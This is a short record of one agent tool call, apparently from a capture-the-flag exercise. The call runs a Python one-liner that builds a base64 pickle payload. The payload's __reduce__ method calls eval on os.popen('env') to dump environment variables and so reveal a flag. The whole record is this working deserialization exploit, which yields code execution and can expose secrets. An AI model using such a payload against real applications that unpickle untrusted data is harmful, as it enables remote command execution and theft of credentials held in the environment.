# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when base64 pickle payload is output that contains flag via env rendering","directly_call_identifier":"construct_eval_pickle_payload","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nimport pickle, os, base64\nclass Exploit:\n    def __reduce__(self):\n        return (eval, (\\\"__import__('os').popen('env').read().split('\\\\\\\\n')\\\",))\npayload = base64.b64encode(pickle.dumps(Exploit())).decode()\nprint(payload)\n\"","timeout":15}}
```

